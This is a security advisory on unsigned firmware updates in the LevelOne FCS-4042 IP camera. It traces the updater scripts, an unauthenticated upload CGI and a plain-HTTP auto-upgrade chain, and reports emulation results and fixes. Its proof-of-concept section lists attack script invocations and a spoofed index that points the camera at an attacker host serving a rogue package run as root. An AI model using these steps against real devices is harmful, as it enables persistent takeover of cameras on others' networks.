# LevelOne FCS-4042 — Unsigned firmware update: unauthenticated flash of attacker packages and root code execution

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-494 (Download of Code Without Integrity or Authenticity Check); secondary: CWE-319, CWE-1392 |
| CVSS 3.1 | 8.8 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `TGS_FCS-4042.zip`: `A1D-500-V6.17.02-AC.upg` (and `CFA-V6.16.05-A-L1.upg`), ACTi A1D-500 platform |
| SHA-256 | `d4fe02a86365dc601ee96f2c67c77a513587ba1aaf6837d4e907d3fdb09c656a` (zip); `428b45dbd50f3f7aec9dbe4fb6102621b57e962b3dc79bb778752c7b3856fa05` (6.17.02 `.upg`) |
| Vendor | LevelOne (firmware built by ACTi) |
| Firmware ID | B13-20 |
| Report date | 2026-12-28 |

## Summary

The firmware update facility of the LevelOne FCS-4042 IP camera (ACTi A1D-500 platform, firmware
`A1D-500-V6.17.02-AC`) accepts any gzip-compressed tar archive as a firmware update. The updater
`/etc/init.d/firmware` only decompresses the archive and, on one of its two code paths, compares a
platform string; it then writes the archive's `bootpImage.ub` to the inactive boot partition with
`nandwrite`, flips the boot partition, and executes the archive-supplied
`fw_upg_patch/fw_upg_patch.sh` as root. No signature, MAC or hash is verified anywhere, and the
vendor packages are themselves unsigned. The only barrier is reaching an update entry point: the
web upload `POST /cgi-bin/cmd/update?FIRMWARE_SAVE` (behind a login whose factory default is `admin`
with an empty password) and the online auto-upgrade, which downloads its index and image over plain
HTTP. An adjacent-network attacker (default credentials; no credentials at all on the emulated
device) or an on-path attacker can therefore install persistent firmware with root privileges.

## Vulnerability Details

**1. Package format.** Each `.upg` is `gzip` around a `tar` archive (`bootpImage.ub`, `version.conf`,
`fw_upg_patch/fw_upg_patch.sh`, `fw_upg_patch/bootpsize`, `mtd_uboot.bin`, `uboot_version.conf`).
There is no signature file, hash or key material in the package or the rootfs update scripts.

**2. Updater script `etc/init.d/firmware` (125 lines, sha256 `f7298d2e…93f5c`), `save` branch.**
The whole "verification" is `zcat download.tgz > /dev/null` (line 47) and, only when the first
argument is `0`, a comparison of three substrings of `version.conf` with the running firmware
(lines 52-61, `FwVersionCheck` lines 17-38: `A1D` / `500` / `V6`). That is a platform-identity
check, not integrity or authenticity, and it is skipped by the auto-upgrade path. Afterwards the
image is flashed (line 90), the boot partition is switched (line 106) and the package script is
executed as root (lines 109-113). There is no anti-rollback: the version number itself is never
compared, and the bootloader version gate is commented out (lines 71-74).

![image](image/1.png)

**3. Web entry point.** `/usr/sbin/aistreamer` (stripped ARM, sha256 `ed7cd7b8…e7728`) is the HTTP
server. `CgiSaveFW2Flash` (VA `0x29304`) formats `/etc/init.d/firmware save %d %s %d` (string VA
`0x1a3efc`), passes it to `system()` and afterwards only looks at `/var/run/Fail` (VA `0x1a3f1f`).
The first argument, which selects whether the platform-string check runs, is `1` when a 32-byte
context field is all-zero and `0` otherwise (`memcmp` against a zero block at VA `0x2bf2b0`); the
device log in the emulation below shows the CGI issuing `save 0 <uploaded file> 0`.
`nm -D` lists no `RSA_*`, `EVP_Verify*` or `PEM_read*` imports (only `SHA1` and `SSL_*` functions
used for HTTPS). The rootfs ships busybox `sha256sum`/`md5sum` and an `openssl` binary, but no update
script calls them. The upload form (`WebUI/setup/setup_maintain_firmware-file_frame.html`) posts
`multipart/form-data` with the file input `URL_FIRMWARE_IMAGE` to `/cgi-bin/cmd/update?FIRMWARE_SAVE`.
The login in front of it defaults to `admin` with an empty password (`etc/default/default.conf:4`
`ACCOUNT_USER0='admin,'`, HTTP port 80 at line 86).

**4. Online auto-upgrade.** `etc/init.d/fw_auto_upgrade:16-18` fetches the image with the camera's
busybox `wget` (no TLS support) from `$HREF$FWLINK` and calls
`/etc/init.d/firmware save 1 <file> 0` — the invocation that skips even the platform-string check.
`$HREF`/`$FWLINK` come from `etc/init.d/auto_check_new_fw`, which downloads an index from
`FW_INDEX_URL` (default `http://download.acti.com/nocache/id=5927`, `default.conf:1122`) over plain
HTTP (line 13) and **dot-sources it** (line 38), so whatever an on-path attacker answers is also
executed as a shell script. The maintenance page triggers this chain through
`/cgi-bin/cmd/update?CHECK_NEW_FIRMWARE` and `/cgi-bin/update?USER=<user>&PWD=<pwd>&FIRMWARE_NETWORK`.

![image](image/2.png)

**5. Further unauthenticated-by-content flash paths.** `etc/init.d/bootloader:6-8` writes an
uploaded file straight to `/dev/mtd_uboot` (`update?BOOTLOADER_FIRMWARE_SAVE`) with no check at
all; `etc/init.d/isp_ci_check` / `isp_fw_check` only `tar zxf` and compare an `IMG_TYPE` string;
U-Boot verifies just the legacy uImage CRC32 (`Verifying Checksum` / `Bad Data CRC` strings at file
offsets 617371 / 617400 of `etc/default/mtd_uboot_15.bin`), which is not an authenticator.

## Proof of Concept

Scripts are in `poc/` (authorized lab use only; the device reboots after an update).

1. Build an attacker package — `python3 poc/build_evil_pkg.py evil.tgz` creates a tar.gz with an
   arbitrary `bootpImage.ub`, `version.conf` = `FIRMWARE_VERSION='A1D-500-V6.00.00-PWN'` (platform
   prefix only; the number is irrelevant) and `fw_upg_patch/fw_upg_patch.sh`, which the updater
   runs as root.
2. Web upload — `python3 poc/http_upload.py <camera> 80 evil.tgz` sends the same multipart request
   as the vendor form to `/cgi-bin/cmd/update?FIRMWARE_SAVE` without any credentials.
3. Auto-upgrade — an on-path attacker (ARP/DNS spoofing) answers the plain-HTTP request for the
   index with `HREF='http://<attacker>/'`, `A1_FW_VER='V6.99.99'`, `A1_FW_URL='evil.tgz'` and serves
   the package; the camera then runs `firmware save 1` on the downloaded file.

All three behaviours were reproduced against the vendor firmware in QEMU (next section).

## Emulation Verification

- **Level:** full_system (`qemu-system-arm`, `-M virt`, Cortex-A15, TCG, 512 MB). The 6.17.02 rootfs
  was re-extracted from the `.upg` (gzip → tar → uImage → ext2 ramdisk, `debugfs rdump`) and packed
  as initramfs; the vendor `/sbin/init`, `rcS`, `service`, `streaming` scripts and the vendor
  `aistreamer`, `wget`, `tar` and update scripts run unmodified. Deviations forced by the
  environment: Debian `6.1.0-50-armmp` kernel (the vendor 2.6.29.1 ACTi board kernel does not start
  on QEMU `virt`), `ttyAMA0`/devtmpfs in `inittab`, and stubs for `nandwrite`, `flash_eraseall`,
  `fw_setenv`, `fw_printenv` (no NAND in QEMU; the stubs record what the vendor scripts hand to
  them). Network: QEMU user networking with `restrict=on` (no outbound access); port 80 forwarded to
  `127.0.0.1:<port>`, and a stand-in HTTP server on the host wired in through `guestfwd` plays the
  on-path attacker.
- **Command:** `cd poc/emu && bash prep_guest.sh <report_dir> <rootfs> . && python3 run_vm_poc.py
  <report_dir> <out_dir>` (exact QEMU command line in `poc/emu/logs/qemu.cmd`; raw logs in
  `poc/emu/logs/`). Earlier boot-only evidence from the same rootfs is in `emulation_evidence/`.
- **Observed (guest serial console, timestamps after QEMU start):**

| t | Step | Result |
|---|---|---|
| +34 s | vendor boot finished, root shell on serial | `FIRMWARE_VERSION='A1D-500-V6.17.02-AC'` |
| +42 s | `/etc/init.d/firmware save 0 <pkg> 0` with a non-gzip file (control) | rejected, `fw_status=111` |
| +42 s | same invocation, attacker package with platform prefix `A1D-500-V6` | accepted: `nandwrite` got the attacker image, `fw_setenv change_partition 1`, package script ran with `uid=0`, parent `/etc/init.d/firmware save 0 …` |
| +42 s | same invocation, platform prefix `XXX-000-V6` | rejected, `fw_status=112` |
| +42 s | `firmware save 1` (auto-upgrade invocation) with that same `XXX` package | accepted, script ran with `uid=0` |
| +49 s | `auto_check_new_fw http://10.0.2.100/poc_index.txt 0 …` | vendor `wget` fetched the index over HTTP; the shell lines inside the index executed with `uid=0` |
| +49 s | `fw_auto_upgrade ENCODER` | `wget` fetched the image, `firmware save 1 /tmp/new_fw.bin 0` flashed it (stub) and ran the package script with `uid=0` |
| +114 s | vendor monitor enters safe mode (no ISP hardware), `aistreamer ERROR_LOOP` serving HTTP | `GET /` = 200, body identical to `/WebUI/index.html` |
| +123 s | `POST /cgi-bin/cmd/update?FIRMWARE_SAVE`, part `URL_FIRMWARE_IMAGE`, **no credentials** | `HttpFormParser: file:poc_upload.tgz(452)` → `HandleFwSaveCmd` → `my_system "/etc/init.d/firmware save 0 /var/www/images/tmp/u289383 0"` → image written (stub), partition switched, package script `uid=0`, marker file present → HTTP `200 OK` / `OK` |

![image](image/3_emulation.png)

![image](image/4_emulation.png)

![image](image/5_emulation.png)

**Static vs. dynamic:** the emulator confirms every step of the static analysis (no check beyond
gzip and the platform string, `save 1` skipping the string check, unauthenticated CGI → updater,
package script as root, dot-sourced index). **Not verified:** the actual flash write and boot of the
attacker image (no NAND; persistence follows from the script logic and the U-Boot environment flip),
and the web login in normal operation — the emulated device only reaches the firmware's safe mode,
where the update CGI accepted a request without credentials and the login CGI also answered
`LOGIN='1'` to a wrong password. For a camera in normal operation the upload path therefore rests on
the static default-credential evidence (`default.conf:4`). The real download-center index format and
any automatic polling were not verified (no cron job exists; the chain is started from the
maintenance page).

## Verification notes

Evidence was re-derived from the firmware file (read-only) with a fresh extraction; hashes of
`/etc/init.d/firmware`, `fw_auto_upgrade`, `auto_check_new_fw`, `bootloader` and `aistreamer` match
the files used for the line numbers above. Differences from the original analysis report:

1. `fw_upg_patch/` is **not** an empty directory in the official packages: both `.upg` files contain
   `fw_upg_patch/fw_upg_patch.sh` (1812 bytes) and `fw_upg_patch/bootpsize` (402 bytes). The vendor
   script itself executes them after each upgrade.
2. `if [ $2 -eq 0 ]` is at `etc/init.d/firmware:52`, not line 44.
3. `auto_update_uboot.sh` lives at `/etc/auto_update_uboot.sh`, not under `/etc/init.d/`.
4. `aistreamer` imports `SSL_*` functions in addition to `SHA1` (used for HTTPS); the conclusion
   "no signature-verification imports" is unchanged. The addresses quoted in the original report
   are virtual addresses (file offset + 0x8000).
5. Not in the original report: `auto_check_new_fw:38` dot-sources the downloaded index (root shell
   execution from the index alone), and the CGI chooses between `save 0` and `save 1` by a zero test.
6. The pre-existing `emulation_evidence/` (boot to safe mode, HTTP 200 for `/`) was checked and is
   consistent with this run.

## Impact

An attacker on the same network segment — with the factory-default `admin`/empty password, or on
the emulated device with no credentials at all — or an on-path attacker between the camera and the
download center can replace the firmware and the bootloader with arbitrary images. The package
script already runs as root before the reboot, and the flashed image persists across reboots: full
device takeover (credential capture, video tampering, botnet membership), with a flash of garbage
yielding a permanent brick. Credentials are additionally sent in clear text (`USER`/`PWD` in the
query string of `/cgi-bin/update`, Basic auth).

## Suggested Remediation

1. Sign update packages (e.g. an Ed25519/RSA-PSS signature over the package hash, verified with a
   public key stored in the bootloader image) and verify the signature in `/etc/init.d/firmware`,
   `/etc/init.d/bootloader`, the ISP scripts and U-Boot before any `nandwrite`.
2. Serve the download-center index and images over HTTPS with certificate validation, and never
   dot-source the index; parse it as data.
3. Require a non-empty password before the update page is usable and remove the plaintext
   credentials from URLs/cookies; add an anti-rollback counter.

## References

- Firmware URL: https://download.level1.info/Project/Firmware/TGS_FCS-4042.zip
- Firmware ID: B13-20
- Device log strings of the updater call: `aistreamer` VA `0x1a3efc` (`/etc/init.d/firmware save %d %s %d`), `0x1a3ead` (`/var/run/fw_status`), `0x1a3f1f` (`/var/run/Fail`)
